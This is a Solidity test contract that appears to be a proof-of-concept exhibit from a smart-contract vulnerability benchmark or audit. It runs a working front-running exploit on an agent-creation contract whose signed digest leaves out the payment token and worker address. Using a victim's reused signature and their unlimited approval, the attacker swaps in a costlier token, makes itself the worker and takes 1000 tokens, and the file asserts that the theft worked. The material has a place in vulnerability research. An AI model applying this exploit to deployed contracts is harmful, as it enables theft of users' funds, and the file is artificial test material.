// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L08_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker;
    MockERC20 token2;
    bytes32 projectId;
    string base64Proposal = "base64Proposal";
    string serverURL = "app.crestal.network";
    bytes signature;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(0xB0B);
        token2 = new MockERC20();

        _setupPayments();
        _setupVictim();
        _sign();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_victim_signature", 1);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            base64Proposal,
            attacker,          // unsigned privateWorkerAddress mutated
            serverURL,
            address(token2),   // unsigned tokenAddress mutated
            signature
        );

        assertEq(token2.balanceOf(victim), 1000e18, "victim paid 1000e18");
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker is worker");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), 1000e18);
    }

    function _setupVictim() private {
        token2.mint(victim, 2000e18);
        vm.prank(victim);
        token2.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private {
        projectId = keccak256("victimProject");
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        signature = abi.encodePacked(r, s, v);
    }
}
